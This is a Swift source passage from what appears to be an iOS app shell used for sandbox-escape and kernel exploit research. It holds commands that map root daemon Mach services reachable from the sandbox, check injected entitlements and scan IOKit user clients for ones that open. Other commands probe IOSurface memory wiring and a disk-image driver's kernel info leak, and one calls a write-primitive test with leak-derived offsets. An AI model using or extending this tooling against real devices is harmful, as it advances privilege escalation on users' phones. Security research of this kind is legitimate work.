            // fm2 with params_base=slot(85). FPOFF defaults to the measured
            // 0x840 (fp_draw = leak - 0x840); SPAN widens the post-draw scan.
            let m: UInt64 = args.count > 1 ? (hex(args[1]) ?? 0x0000414243444546)
                                           : 0x0000414243444546
            let b: UInt64 = args.count > 2 ? (hex(args[2]) ?? 0x101) : 0x101
            let c: Int    = args.count > 3 ? (Int(args[3]) ?? 3) : 3
            let o: UInt64 = args.count > 4 ? (hex(args[4]) ?? 0x840) : 0x840
            let s: Int    = args.count > 5 ? Int(hex(args[5]) ?? 0x4000) : 0x4000
            return ShadingSelftest.runFM2Write(marker: m, bound: b, paramsSlot: 85,
                                               count: c, fpOff: o, spanBytes: s)
        }
        let base: UInt64?
        if args.count > 0, args[0] != "-", args[0] != "none" {
            base = hex(args[0])
        } else {
            base = nil
        }
        let count: UInt64 = args.count > 1 ? (UInt64(args[1]) ?? 3) : 3
        let baseSlot = args.count > 2 ? (Int(args[2]) ?? 93) : 93
        let r = args.count > 3 ? (Int(args[3]) ?? 95) : 95
        let pad = args.count > 4 ? (Int(args[4]) ?? 100) : 100
        let save = args.last != "nosave"
        return ShadingSelftest.run(baseBits: base, count: count,
                                  baseSlot: baseSlot, meshBits: nil,
                                  meshSlot: 95, r: r, pad: pad,
                                  saveBitmap: save)
    }

    private func cmdUname(args: [String]) -> String {
        func s(_ name: String) -> String {
            var size = 0
            guard sysctlbyname(name, nil, &size, nil, 0) == 0, size > 0 else { return "?" }
            var buf = [UInt8](repeating: 0, count: size)
            guard sysctlbyname(name, &buf, &size, nil, 0) == 0 else { return "?" }
            return String(decoding: buf.prefix(size).filter { $0 != 0 }, as: UTF8.self)
        }
        // sysctlbyname instead of raw utsname offsets — the utsname char
        // arrays come back mangled through the Swift tuple import.
        if args.contains("-a") {
            return "\(s("kern.ostype")) \(s("kern.hostname")) \(s("kern.osrelease")) " +
                   "\(s("kern.version")) \(s("hw.machine"))\n"
        }
        return s("kern.ostype") + "\n"
    }

    private func cmdLS(args: [String]) -> String {
        let fm = FileManager.default
        let long = args.contains("-l")
        let path = resolve(args.first { !$0.hasPrefix("-") } ?? ".")
        // opendir() first: it sets errno on failure, whereas
        // FileManager.contentsOfDirectory throws an NSError and leaves
        // errno untouched — the old message could print a stale "(errno 0)"
        // for a directory that plainly does not exist.
        guard let dir = opendir(path) else {
            return "ls: \(path): \(String(cString: strerror(errno)))\n"
        }
        closedir(dir)
        guard let entries = try? fm.contentsOfDirectory(atPath: path) else {
            return "ls: \(path): cannot enumerate directory\n"
        }
        let names = entries.sorted()
        if !long {
            return names.isEmpty ? "" : names.joined(separator: "\n") + "\n"
        }
        let df = DateFormatter()
        df.dateFormat = "MMM d HH:mm"
        df.locale = Locale(identifier: "en_US_POSIX")
        var lines: [String] = []
        for name in names {
            let full = path + "/" + name
            guard let attrs = try? fm.attributesOfItem(atPath: full) else { continue }
            let type = attrs[.type] as? FileAttributeType ?? .typeUnknown
            let perms = (attrs[.posixPermissions] as? Int) ?? 0
            let size = (attrs[.size] as? Int) ?? 0
            let date = (attrs[.modificationDate] as? Date) ?? Date()
            let typeChar: String
            switch type {
            case .typeDirectory: typeChar = "d"
            case .typeSymbolicLink: typeChar = "l"
            default: typeChar = "-"
            }
            var mode = typeChar
            for shift in [6, 3, 0] {
                let tri = (perms >> shift) & 0o7
                mode += (tri & 4 != 0 ? "r" : "-") + (tri & 2 != 0 ? "w" : "-") +
                        (tri & 1 != 0 ? "x" : "-")
            }
            lines.append("\(mode) \(String(format: "%8d", size)) \(df.string(from: date)) \(name)")
        }
        return lines.isEmpty ? "" : lines.joined(separator: "\n") + "\n"
    }

    private func cmdCat(args: [String]) {
        guard !args.isEmpty else { emit("cat: missing file operand\n"); return }
        for arg in args {
            let path = resolve(arg)
            // open() first for an accurate errno; FileHandle(forReadingAtPath:)
            // returns nil without setting errno.
            let fd = open(path, O_RDONLY)
            guard fd >= 0 else {
                emit("cat: \(path): \(String(cString: strerror(errno)))\n")
                continue
            }
            // Not a failable initializer on this SDK: fd ownership passes to
            // the FileHandle, and the `defer` below closes it.
            let fh = FileHandle(fileDescriptor: fd, closeOnDealloc: false)
            defer { try? fh.close() }
            var total = 0
            while isAlive, total < 512 * 1024 {
                guard let chunk = try? fh.read(upToCount: 65536), !chunk.isEmpty else { break }
                onData?(chunk)
                total += chunk.count
            }
        }
    }

    private func cmdPS() -> String {
        // sysctl(KERN_PROC_ALL) is EPERM inside the app container; use the
        // libproc enumeration instead.
        let bufCount = 4096
        var pids = [pid_t](repeating: 0, count: bufCount)
        let n = c_proc_listallpids(&pids, Int32(bufCount * MemoryLayout<pid_t>.stride))
        guard n > 0 else {
            return "ps: process list unavailable (errno \(errno) — the container " +
                   "sandbox denies process enumeration; readable after stage C)\n"
        }
        let sorted = pids.prefix(Int(n)).sorted()
        var lines: [String] = []
        // libproc caps the result at the buffer size; say so rather than
        // silently presenting a short list as the whole process table.
        if Int(n) >= bufCount {
            lines.append("ps: process table larger than the \(bufCount)-entry " +
                         "buffer — list truncated")
        }
        lines.append("    PID    UID  COMMAND")
        for pid in sorted {
            var bsd = proc_bsdshortinfo()
            let ok = c_proc_pidinfo(pid, PROC_PIDT_SHORTBSDINFO, 0, &bsd,
                                    Int32(MemoryLayout<proc_bsdshortinfo>.size))
            let uid: UInt32 = ok == Int32(MemoryLayout<proc_bsdshortinfo>.size)
                ? bsd.pbsd_ruid : 9999
            lines.append(String(format: "%6d %6d  %@", pid, uid, cstr(bsd.pbsd_comm)))
        }
        return lines.joined(separator: "\n") + "\n"
    }

    /// daemons [root|reach|KW] — inventory the system launchd job table from the
    /// plists the sandbox CAN read, reporting each job's UserName and program.
    /// This is the ground truth for "which process, as which uid, could consume
    /// my file" without libproc (which is EPERM in-container). `root` prints only
    /// uid-0 jobs; a keyword filters on label/program. `reach` additionally
    /// extracts every root job's declared `MachServices` and tests
    /// `bootstrap_look_up2` against each from THIS app's sandbox — the
    /// reachability half of the root-attack-surface audit. Read-only.
    private func cmdDaemons(_ args: [String]) -> String {
        let dirs = ["/System/Library/LaunchDaemons",
                    "/System/Cryptexes/App/System/Library/LaunchDaemons",
                    "/System/Library/LaunchAgents",
                    "/System/Cryptexes/App/System/Library/LaunchAgents"]
        let mode = args.first?.lowercased()
        let wantRoot = mode == "root"
        let reach = mode == "reach"
        let kw = (mode).flatMap { ($0 == "root" || $0 == "reach") ? nil : $0 }
        struct Job {
            let user: String; let label: String; let prog: String
            let disabled: Bool; let mach: [String]
        }
        var jobs: [Job] = []
        var scanned = 0
        for dir in dirs {
            guard let names = try? FileManager.default.contentsOfDirectory(atPath: dir) else { continue }
            for n in names where n.hasSuffix(".plist") {
                let full = dir + "/" + n
                guard let data = FileManager.default.contents(atPath: full),
                      let obj = try? PropertyListSerialization.propertyList(
                          from: data, options: [], format: nil),
                      let d = obj as? [String: Any] else { continue }
                scanned += 1
                let label = (d["Label"] as? String) ?? n
                let user = (d["UserName"] as? String) ?? "root"
                var prog = (d["Program"] as? String) ?? ""
                if prog.isEmpty, let pa = d["ProgramArguments"] as? [String],
                   let first = pa.first { prog = first }
                let disabled = (d["Disabled"] as? Bool) ?? false
                let mach = (d["MachServices"] as? [String: Any]).map { Array($0.keys) } ?? []
                jobs.append(Job(user: user, label: label, prog: prog,
                                disabled: disabled, mach: mach.sorted()))
            }
        }
        // Collapse the two dirs' duplicates on Label.
        var seen = Set<String>()
        jobs = jobs.filter { seen.insert($0.label).inserted }

        if reach {
            // Reachability oracle: bootstrap_look_up2 for every declared root
            // MachService. KERN_SUCCESS means the sandbox allow-list admits this
            // app — the prerequisite for feeding the root parser anything.
            guard let lib = dlopen("/usr/lib/libSystem.B.dylib", RTLD_LAZY) else {
                return "daemons reach: dlopen libSystem failed\n"
            }
            defer { dlclose(lib) }
            typealias GetPort = @convention(c) (UInt32, Int32,
                                                UnsafeMutablePointer<UInt32>?) -> Int32
            typealias Lookup = @convention(c) (UInt32, UnsafePointer<CChar>,
                                               UnsafeMutablePointer<UInt32>?,
                                               Int32, UInt64) -> Int32
            typealias Dealloc = @convention(c) (UInt32, UInt32) -> Int32
            guard let fTask = dlsym(lib, "mach_task_self_"),
                  let fGet = dlsym(lib, "task_get_special_port"),
                  let fLook = dlsym(lib, "bootstrap_look_up2"),
                  let fDealloc = dlsym(lib, "mach_port_deallocate") else {
                return "daemons reach: dlsym failed\n"
            }
            let getPort = unsafeBitCast(fGet, to: GetPort.self)
            let look = unsafeBitCast(fLook, to: Lookup.self)
            let dealloc = unsafeBitCast(fDealloc, to: Dealloc.self)
            let task = fTask.assumingMemoryBound(to: UInt32.self).pointee
            var bp: UInt32 = 0
            _ = getPort(task, 4, &bp)
            let roots = jobs.filter { $0.user == "root" }
            var tested = 0
            var hits: [String] = []
            for j in roots {
                for svc in j.mach {
                    tested += 1
                    var port: UInt32 = 0
                    let kr = svc.withCString { look(bp, $0, &port, 0, 0) }
                    if kr == 0 && port != 0 {
                        hits.append("  REACHABLE  \(svc)  [\(j.label)]  \(j.prog)")
                        _ = dealloc(task, port)
                    }
                }
            }
            var out = "daemons reach: \(jobs.count) jobs, \(roots.count) root, "
            out += "bootstrap=0x\(String(bp, radix: 16))\n"
            out += "  root mach services declared: \(tested), reachable: \(hits.count)\n"
            let hitsText = hits.sorted().joined(separator: "\n")
            if !hitsText.isEmpty { out += hitsText + "\n" }
            out += "\n"
            return out
        }

        var counts: [String: Int] = [:]
        for j in jobs { counts[j.user, default: 0] += 1 }
        let summary = counts.sorted { $0.value > $1.value }
            .map { "\($0.key)=\($0.value)" }.joined(separator: " ")

        var shown = jobs.filter { wantRoot ? $0.user == "root" : true }
        if let kw = kw {
            shown = shown.filter { $0.label.lowercased().contains(kw) || $0.prog.lowercased().contains(kw) }
        }
        shown.sort { ($0.user, $0.label) < ($1.user, $1.label) }
        var out = "daemons: scanned \(scanned) plist(s), \(jobs.count) job(s)\n"
        out += "  by user: \(summary)\n"
        out += "  showing \(shown.count)\(wantRoot ? " root" : "") job(s)\n"
        for j in shown {
            out += String(format: "  %-14@ %@%@\n", j.user as NSString, j.label,
                          j.disabled ? "  [disabled]" : "")
            if !j.prog.isEmpty { out += "        \(j.prog)\n" }
            if wantRoot && !j.mach.isEmpty {
                out += "        mach: \(j.mach.joined(separator: " "))\n"
            }
        }
        return out
    }

    /// §3.1 reachability probe [O-in-the-making]: can THIS app container see
    /// (IOServiceGetMatchingService) and open (IOServiceOpen type 0) the
    /// service stacks BYPASS_DESIGN §3.1 rides? Its open item is verbatim:
    /// "client reachability from an arbitrary app is unproven until it is
    /// named" — this names it empirically, reporting the REAL return codes,
    /// whatever they are. Read-only: every handle opened is closed at once.
    /// Reached via dlopen/dlsym (same philosophy as the libproc bridge above:
    /// no bridging header; IOKit's iOS header surface is not app-facing).
    private func cmdEntitlements() -> String {
        // Dump our own process entitlements (AMFI's view at exec time) via
        // SecTaskCopyValueForEntitlement — verifies whether the injected
        // com.apple.applejpegdriver.* keys survived signing/provisioning.
        guard let d = dlopen("/System/Library/Frameworks/Security.framework/Security", RTLD_LAZY),
              let fCreate = dlsym(d, "SecTaskCreateFromSelf"),
              let fCopy = dlsym(d, "SecTaskCopyValueForEntitlement") else {
            return "ent: Security framework symbols missing\n"
        }
        typealias CreateFn = @convention(c) (CFAllocator?, AnyObject?) -> AnyObject?
        typealias CopyFn = @convention(c) (AnyObject, CFString) -> CFTypeRef?
        let create = unsafeBitCast(fCreate, to: CreateFn.self)
        let copy = unsafeBitCast(fCopy, to: CopyFn.self)
        guard let task = create(kCFAllocatorDefault, nil) else { return "ent: SecTaskCreateFromSelf failed\n" }
        var out = "ent (SecTask view of self):\n"
        for key in ["com.apple.applejpegdriver.ajpegtestapp",
                    "com.apple.applejpegdriver.poweron",
                    "get-task-allow",
                    "application-identifier"] {
            if let v = copy(task, key as CFString) {
                out += "  \(key) = \(v)\n"
            } else {
                out += "  \(key) = (absent)\n"
            }
        }
        return out
    }

    /// `reg [NAME] [KEY]` — dump an IOKit service's class, registry path and
    /// properties. Used to read IOUserClientClass / IOUserClientEntitlements
    /// and the provider chain for a matched service without external tools.
    private func cmdRegistry(args: [String]) -> String {
        var full = false
        var rest = args
        if let i = rest.firstIndex(of: "-full") { full = true; rest.remove(at: i) }
        let name = rest.first ?? "H1xANELoadBalancer"
        let key = rest.count > 1 ? rest[1] : nil
        guard let kit = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit", RTLD_LAZY) else {
            return "reg: dlopen IOKit failed\n"
        }
        defer { dlclose(kit) }
        guard let fMatch = dlsym(kit, "IOServiceMatching"),
              let fGet = dlsym(kit, "IOServiceGetMatchingService"),
              let fProps = dlsym(kit, "IORegistryEntryCreateCFProperties"),
              let fProp = dlsym(kit, "IORegistryEntryCreateCFProperty"),
              let fPath = dlsym(kit, "IORegistryEntryGetPath"),
              let fClass = dlsym(kit, "IOObjectGetClass") else {
            return "reg: dlsym missing\n"
        }
        let ioMatch = unsafeBitCast(fMatch, to:
            (@convention(c) (UnsafePointer<CChar>) -> UnsafeMutableRawPointer?).self)
        let ioGet = unsafeBitCast(fGet, to:
            (@convention(c) (UInt32, UnsafeMutableRawPointer?) -> UInt32).self)
        typealias PropsFn = @convention(c) (UInt32, UnsafeRawPointer?,
            UnsafeMutablePointer<Unmanaged<CFMutableDictionary>?>?, UInt32) -> Int32
        typealias PropFn = @convention(c) (UInt32, CFString, UnsafeRawPointer?,
            UInt32) -> Unmanaged<CFTypeRef>?
        typealias PathFn = @convention(c) (UInt32, UnsafeMutablePointer<CChar>?,
            UInt32) -> Int32
        typealias ClassFn = @convention(c) (UInt32,
            UnsafeMutablePointer<CChar>?) -> Int32
        let getProps = unsafeBitCast(fProps, to: PropsFn.self)
        let getProp = unsafeBitCast(fProp, to: PropFn.self)
        let getPath = unsafeBitCast(fPath, to: PathFn.self)
        let getClass = unsafeBitCast(fClass, to: ClassFn.self)

        guard let dict = ioMatch(name) else { return "reg: IOServiceMatching failed\n" }
        let svc = ioGet(0, dict)
        guard svc != 0 else { return "reg: \(name) not present\n" }
        var cname = [CChar](repeating: 0, count: 128)
        let ckr = cname.withUnsafeMutableBufferPointer { getClass(svc, $0.baseAddress) }
        var path = [CChar](repeating: 0, count: 512)
        let pkr = path.withUnsafeMutableBufferPointer {
            getPath(svc, $0.baseAddress, UInt32($0.count))
        }
        var out = ["reg: \(name) → class=\(ckr == 0 ? String(cString: cname) : "?")" +
                   " path=\(pkr == 0 ? String(cString: path) : "?")"]
        if let key {
            let cfKey = key as CFString
            if let v = getProp(svc, cfKey, nil, 0)?.takeRetainedValue() {
                out.append("  \(key) = \(full ? "\(v)" : String(describing: v).prefix(512))")
            } else {
                out.append("  \(key) = (absent)")
            }
            return out.joined(separator: "\n") + "\n"
        }
        var propsRef: Unmanaged<CFMutableDictionary>? = nil
        let pr = getProps(svc, nil, &propsRef, 0)
        guard pr == 0, let props = propsRef?.takeRetainedValue() else {
            return out.joined(separator: "\n") + "\n  (no properties; kr=\(pr))\n"
        }
        let ns = props as NSDictionary as? [String: Any] ?? [:]
        for k in ns.keys.sorted() {
            let v = String(describing: ns[k]!)
            out.append("  \(k) = \(full ? v : String(v.prefix(512)))")
        }
        return out.joined(separator: "\n") + "\n"
    }

    private func cmdSvcScan(args: [String]) -> String {
        // Enumerate every node in the IOService plane and try IOServiceOpen on
        // it, reporting which open and at which types. `probe NAME` and
        // `reg NAME` can only reach a service whose *class* is NAME via
        // IOServiceMatching, but a driver's user-client class is rarely
        // published as its own service, so name matching under-reports the
        // app-reachable set. Walking the live registry and opening each node
        // shows the definitive surface a sandboxed app can drive.
        let showAll = args.contains("all")
        let cap = args.compactMap { Int($0) }.first ?? 20000
        guard let kit = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit", RTLD_LAZY) else {
            return "svcscan: dlopen IOKit failed (errno \(errno))\n"
        }
        defer { dlclose(kit) }
        guard let fRoot = dlsym(kit, "IORegistryGetRootEntry"),
              let fIter = dlsym(kit, "IORegistryEntryCreateIterator"),
              let fNext = dlsym(kit, "IOIteratorNext"),
              let fClass = dlsym(kit, "IOObjectGetClass"),
              let fRel = dlsym(kit, "IOObjectRelease"),
              let fOpen = dlsym(kit, "IOServiceOpen"),
              let fClose = dlsym(kit, "IOServiceClose"),
              let fTask = dlsym(kit, "mach_task_self_") else {
            return "svcscan: IOKit symbols missing via dlsym\n"
        }
        let getRoot = unsafeBitCast(fRoot, to: (@convention(c) (UInt32) -> UInt32).self)
        let createIter = unsafeBitCast(fIter, to: (@convention(c)
            (UInt32, UnsafePointer<CChar>, UInt32, UnsafeMutablePointer<UInt32>?) -> Int32).self)
        let iterNext = unsafeBitCast(fNext, to: (@convention(c) (UInt32) -> UInt32).self)
        let getClass = unsafeBitCast(fClass, to: (@convention(c)
            (UInt32, UnsafeMutablePointer<CChar>?) -> Int32).self)
        let objRel = unsafeBitCast(fRel, to: (@convention(c) (UInt32) -> Int32).self)
        let ioOpen = unsafeBitCast(fOpen, to: (@convention(c)
            (UInt32, UInt32, UInt32, UnsafeMutablePointer<UInt32>?) -> Int32).self)
        let ioClose = unsafeBitCast(fClose, to: (@convention(c) (UInt32) -> Int32).self)
        let task = fTask.assumingMemoryBound(to: UInt32.self).pointee

        let root = getRoot(0)
        guard root != 0 else { return "svcscan: IORegistryGetRootEntry failed\n" }
        var iter: UInt32 = 0
        let ckr = "IOService".withCString { createIter(root, $0, 0x1, &iter) }
        guard ckr == 0, iter != 0 else {
            return "svcscan: IORegistryEntryCreateIterator kr=\(ckr)\n"
        }
        var seen = Set<String>()
        var openable: [(String, [UInt32])] = []
        var total = 0
        // Walk first, release later. Releasing registry entries while
        // kIORegistryIterateRecursively is still descending can truncate the
        // iterator's internal recursion stack (observed: the walk returns 39
        // nodes instead of ~2000), so collect the ports, then process them.
        var ports: [UInt32] = []
        var scanned = 0
        var attempt = 0
        repeat {
            attempt += 1
            ports.removeAll(keepingCapacity: true)
            scanned = 0
            _ = objRel(iter)
            iter = 0
            _ = "IOService".withCString { createIter(root, $0, 0x1, &iter) }
            if iter == 0 { break }
            while scanned < cap {
                let e = iterNext(iter)
                if e == 0 { break }
                scanned += 1
                ports.append(e)
            }
        } while scanned < 100 && attempt < 4
        _ = objRel(iter)
        for e in ports {
            var cbuf = [CChar](repeating: 0, count: 256)
            let ckr2 = cbuf.withUnsafeMutableBufferPointer { getClass(e, $0.baseAddress) }
            let cname = ckr2 == 0 ? String(cString: cbuf) : "?"
            total += 1
            if seen.count < 4000 && !seen.contains(cname) {
                seen.insert(cname)
                var types: [UInt32] = []
                for t in 0..<8 {
                    var conn: UInt32 = 0
                    if ioOpen(e, task, UInt32(t), &conn) == 0 {
                        types.append(UInt32(t))
                        _ = ioClose(conn)
                    }
                }
                if !types.isEmpty { openable.append((cname, types)) }
            }
            _ = objRel(e)
        }
        _ = objRel(root)
        var out = "svcscan: scanned \(total) nodes, \(seen.count) unique classes (attempts \(attempt))\n"
        out += "OPENABLE (\(openable.count)):\n"
        for (name, types) in openable.sorted(by: { $0.0 < $1.0 }) {
            out += "  \(name)  types=[\(types.map { String($0) }.joined(separator: ","))]\n"
        }
        if showAll {
            out += "all classes (\(seen.count)):\n"
            for name in seen.sorted() { out += "  \(name)\n" }
        }
        return out
    }

    private func cmdProbe(args: [String]) -> String {
        var sweep = false
        var methods = false
        var mjpeg = false
        var dcpwire = false
        var names = args
        if let i = names.firstIndex(of: "-types") {
            sweep = true
            names.remove(at: i)
        }
        if let i = names.firstIndex(of: "-methods") {
            methods = true
            names.remove(at: i)
        }
        if let i = names.firstIndex(of: "-mjpeg") {
            methods = true
            mjpeg = true
            names.remove(at: i)
            // probe -mjpeg [TYPE] — a bare numeric arg is the type, not the name
            if let t = names.first, UInt32(t) != nil {
                names[0] = "AppleJPEGDriver"
                if names.count == 1 { names.append(t) }
            }
        }
        if let i = names.firstIndex(of: "-dcpwire") {
            dcpwire = true
            names.remove(at: i)
        }
        var surfoext = false
        if let i = names.firstIndex(of: "-surfoext") {
            surfoext = true
            names.remove(at: i)
        }
        var didevice = false
        var dideviceType: UInt32 = 0
        if let i = names.firstIndex(of: "-didevice") {
            didevice = true
            names.remove(at: i)
            // optional trailing type arg, e.g. probe -didevice 1
            if let t = names.first, let tv = UInt32(t) {
                dideviceType = tv
                names.remove(at: names.startIndex)
            }
        }
        let candidates = names.isEmpty ? [
            "AppleT8110DART",        // class of every §3.1 dart-* instance
            "AGXAccelerator",        // sgx — the 27.2 negative-control stack
            "AppleAVD",              // dart-avd: VideoToolbox decode sessions
            "H11ANEIn",              // dart-ane  (correct name; "AppleANE" = wrong)
            "AppleJPEGDriver",       // dart-jpeg0/1
            "AppleH13CamIn",         // dart-isp  (correct name; "AppleISP" = wrong)
            "IOMobileFramebuffer",   // dart-dcp
            "AppleUSBHostController" // dart-usb — the §3.1 PRIMARY candidate
        ] : names
        guard let kit = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit", RTLD_LAZY) else {
            return "probe: dlopen IOKit failed (errno \(errno))\n"
        }
        defer { dlclose(kit) }
        guard let fMatch = dlsym(kit, "IOServiceMatching"),
              let fGet = dlsym(kit, "IOServiceGetMatchingService"),
              let fOpen = dlsym(kit, "IOServiceOpen"),
              let fClose = dlsym(kit, "IOServiceClose"),
              let fTask = dlsym(kit, "mach_task_self_") else {
            return "probe: IOKit symbols missing via dlsym\n"
        }
        let ioMatch = unsafeBitCast(fMatch, to: (@convention(c)
            (UnsafePointer<CChar>) -> UnsafeMutableRawPointer?).self)
        let ioGet = unsafeBitCast(fGet, to: (@convention(c)
            (UInt32, UnsafeMutableRawPointer?) -> UInt32).self)
        let ioOpen = unsafeBitCast(fOpen, to: (@convention(c)
            (UInt32, UInt32, UInt32, UnsafeMutablePointer<UInt32>?) -> Int32).self)
        let ioClose = unsafeBitCast(fClose, to: (@convention(c)
            (UInt32) -> Int32).self)
        let task = fTask.assumingMemoryBound(to: UInt32.self).pointee
        /// signed kern_return → unsigned 32-bit hex + common IOKit names
        /// (two's-complement decode, e.g. -0x1ffffd3e → 0xe00002c2).
        func kern(_ k: Int32) -> String {
            let u = UInt32(bitPattern: k)
            switch u {
            case 0: return "0x0(success)"
            case 0xE00002C0: return "0xe00002c0(NoDevice)"
            case 0xE00002C1: return "0xe00002c1(NotPrivileged)"
            case 0xE00002C2: return "0xe00002c2(BadArgument)"
            case 0xE00002C6: return "0xe00002c6(StillOpen)"
            case 0xE00002C7: return "0xe00002c7(Unsupported)"
            default: return "0x" + String(u, radix: 16)
            }
        }
        if dcpwire {
            // Probe whether IOSurface backing pages are wired (like Metal noCopy)
            // or can be freed via madvise(MADV_DONTNEED).  Calls via dlopen so
            // SSHServer.swift needs no IOSurface import.
            guard let fwk = dlopen("/System/Library/Frameworks/IOSurface.framework/IOSurface", RTLD_LAZY)
            else { return "probe -dcpwire: dlopen IOSurface failed\n" }
            typealias CreateFn = @convention(c) (CFDictionary) -> UnsafeMutableRawPointer?
            typealias LockFn   = @convention(c) (UnsafeMutableRawPointer, UInt32, UnsafeMutablePointer<UInt32>?) -> Int32
            typealias BaseAddrFn = @convention(c) (UnsafeMutableRawPointer) -> UnsafeMutableRawPointer
            typealias AllocSizeFn = @convention(c) (UnsafeMutableRawPointer) -> Int
            guard let pCreate   = dlsym(fwk, "IOSurfaceCreate"),
                  let pLock     = dlsym(fwk, "IOSurfaceLock"),
                  let pUnlock   = dlsym(fwk, "IOSurfaceUnlock"),
                  let pBase     = dlsym(fwk, "IOSurfaceGetBaseAddress"),
                  let pAllocSz  = dlsym(fwk, "IOSurfaceGetAllocSize")
            else { return "probe -dcpwire: dlsym IOSurface symbols missing\n" }
            let createFn  = unsafeBitCast(pCreate,  to: CreateFn.self)
            let lockFn    = unsafeBitCast(pLock,    to: LockFn.self)
            let unlockFn  = unsafeBitCast(pUnlock,  to: LockFn.self)
            let baseFn    = unsafeBitCast(pBase,    to: BaseAddrFn.self)
            let allocSzFn = unsafeBitCast(pAllocSz, to: AllocSizeFn.self)
            let pageSize = 0x4000
            let allocSz  = pageSize * 4
            let props: NSDictionary = [
                "IOSurfaceWidth":          256,
                "IOSurfaceHeight":         1,
                "IOSurfaceBytesPerElement": 4,
                "IOSurfaceAllocSize":      allocSz,
            ]
            guard let surf = createFn(props as CFDictionary) else {
                return "probe -dcpwire: IOSurfaceCreate failed\n"
            }
            _ = lockFn(surf, 0, nil)
            let base = baseFn(surf)
            let sz   = allocSzFn(surf)
            let sentinel: UInt32 = 0xABCDABCD
            for i in stride(from: 0, to: sz, by: 4) {
                (base + i).storeBytes(of: sentinel, as: UInt32.self)
            }
            _ = unlockFn(surf, 0, nil)
            _ = lockFn(surf, 0, nil)
            let va = UInt(bitPattern: base)
            let aligned = va & ~(UInt(pageSize) - 1)
            let madv_rc = madvise(UnsafeMutableRawPointer(bitPattern: aligned)!, sz, 4)
            let readBack = (base).load(as: UInt32.self)
            _ = unlockFn(surf, 0, nil)
            let wired = (readBack == sentinel)
            return String(format: "probe -dcpwire: madvise_rc=%d readBack=0x%08x " +
                          "wiring=%@ surfSz=%d\n",
                          madv_rc, readBack,
                          wired ? "WIRED(madvise-noop)" : "FREE(madvise-worked)", sz)
        }
        if surfoext {
            // Test whether an IOSurface created with kIOSurfaceMemoryRegion
            // (external anon-mmap backing) has its pages wired by IOSurface or
            // whether they remain non-wired (freeable via MADV_FREE_REUSABLE).
            // If pages are NOT wired, external-memory IOSurface + scaler shadow
            // cache gives us a §4B formation path without JPEG ent patches.
            guard let fwk = dlopen("/System/Library/Frameworks/IOSurface.framework/IOSurface", RTLD_LAZY)
            else { return "probe -surfoext: dlopen IOSurface failed\n" }
            typealias CreateFn   = @convention(c) (CFDictionary) -> UnsafeMutableRawPointer?
            typealias LockFn     = @convention(c) (UnsafeMutableRawPointer, UInt32, UnsafeMutablePointer<UInt32>?) -> Int32
            typealias BaseAddrFn = @convention(c) (UnsafeMutableRawPointer) -> UnsafeMutableRawPointer
            guard let pCreate = dlsym(fwk, "IOSurfaceCreate"),
                  let pLock   = dlsym(fwk, "IOSurfaceLock"),
                  let pUnlock = dlsym(fwk, "IOSurfaceUnlock"),
                  let pBase   = dlsym(fwk, "IOSurfaceGetBaseAddress")
            else { return "probe -surfoext: dlsym IOSurface symbols missing\n" }
            let createFn = unsafeBitCast(pCreate, to: CreateFn.self)
            let lockFn   = unsafeBitCast(pLock,   to: LockFn.self)
            let unlockFn = unsafeBitCast(pUnlock, to: LockFn.self)
            let baseFn   = unsafeBitCast(pBase,   to: BaseAddrFn.self)
            let pageSize = 0x4000
            let mmapSz   = pageSize * 4  // 64 KB anon mmap
            // Allocate anon mmap (plain userspace memory, not IOSurface-owned)
            let mmapPtr = mmap(nil, mmapSz, PROT_READ|PROT_WRITE,
                               MAP_ANON|MAP_PRIVATE, -1, 0)
            guard mmapPtr != MAP_FAILED else {
                return "probe -surfoext: mmap failed errno=\(errno)\n"
            }
            defer { munmap(mmapPtr, mmapSz) }
            let sentinel: UInt32 = 0xBEEFCAFE
            (mmapPtr!).storeBytes(of: sentinel, as: UInt32.self)
            // Create IOSurface with kIOSurfaceMemoryRegion = our mmap VA
            let mmapInt = Int(bitPattern: mmapPtr)
            let props: NSDictionary = [
                "IOSurfaceWidth":           256,
                "IOSurfaceHeight":          1,
                "IOSurfaceBytesPerElement": 4,
                "IOSurfaceAllocSize":       mmapSz,
                "IOSurfaceMemoryRegion":    mmapInt,
            ]
            guard let surf = createFn(props as CFDictionary) else {
                // kIOSurfaceMemoryRegion may not be supported on this iOS version
                return "probe -surfoext: IOSurfaceCreate(MemoryRegion) returned NULL " +
                       "(kIOSurfaceMemoryRegion unsupported or addr not page-aligned)\n"
            }
            // Note: surf leaks (same pattern as dcpwire — probe-only, no leak concern)
            _ = lockFn(surf, 0, nil)
            let surfBase = baseFn(surf)
            let surfSentinel = surfBase.load(as: UInt32.self)
            _ = unlockFn(surf, 0, nil)
            // MADV_FREE_REUSABLE on the anon mmap backing
            let madv_rc = madvise(mmapPtr, mmapSz, MADV_FREE_REUSABLE)
            // CPU readback through the original mmap pointer
            let readBack = mmapPtr!.load(as: UInt32.self)
            // Also read through IOSurface base (same physical pages if not copied)
            _ = lockFn(surf, 0, nil)
            let surfReadBack = surfBase.load(as: UInt32.self)
            _ = unlockFn(surf, 0, nil)
            let wired = (readBack == sentinel)
            return String(format: "probe -surfoext: mmapSentinel=0x%08x " +
                          "surfSentinel=0x%08x madv_rc=%d " +
                          "mmapReadBack=0x%08x surfReadBack=0x%08x " +
                          "wiring=%@ mmapSz=%d\n",
                          sentinel, surfSentinel, madv_rc,
                          readBack, surfReadBack,
                          wired ? "WIRED(madvise-noop)" : "FREE(madvise-worked)",
                          mmapSz)
        }
        if didevice {
            // F1 candidate: DIDeviceIOUserClient / AppleDiskImageDevice
            // Dispatch table @ KC 0xfffffff007d685a8 [O]; sel[6]: 1 scalar in,
            // 0xc58 struct out — copies 3160 bytes from device_obj+0x9c+counter*0xc58
            // to userspace with no dst-zeroing on the copy path [O].
            // Service: AppleDiskImageDevice (provider for DIDeviceIOUserClient).
            // May be absent on a stock device without a mounted disk image.
            let diSvc = "AppleDiskImageDevice"
            guard let dict = ioMatch(diSvc) else {
                return "probe -didevice: IOServiceMatching(\"\(diSvc)\") returned NULL\n"
            }
            let svc = ioGet(0, dict)
            var out = ["probe -didevice: svc=0x\(String(svc, radix: 16)) " +
                       "(0=no AppleDiskImageDevice instance present on this device)"]
            guard svc != 0 else {
                out.append("  → DIDeviceIOUserClient unreachable (no disk image mounted)")
                out.append("  → to test: mount a disk image first, then re-run probe -didevice")
                return out.joined(separator: "\n") + "\n"
            }
            // Type sweep 0–7 to find the working connection type
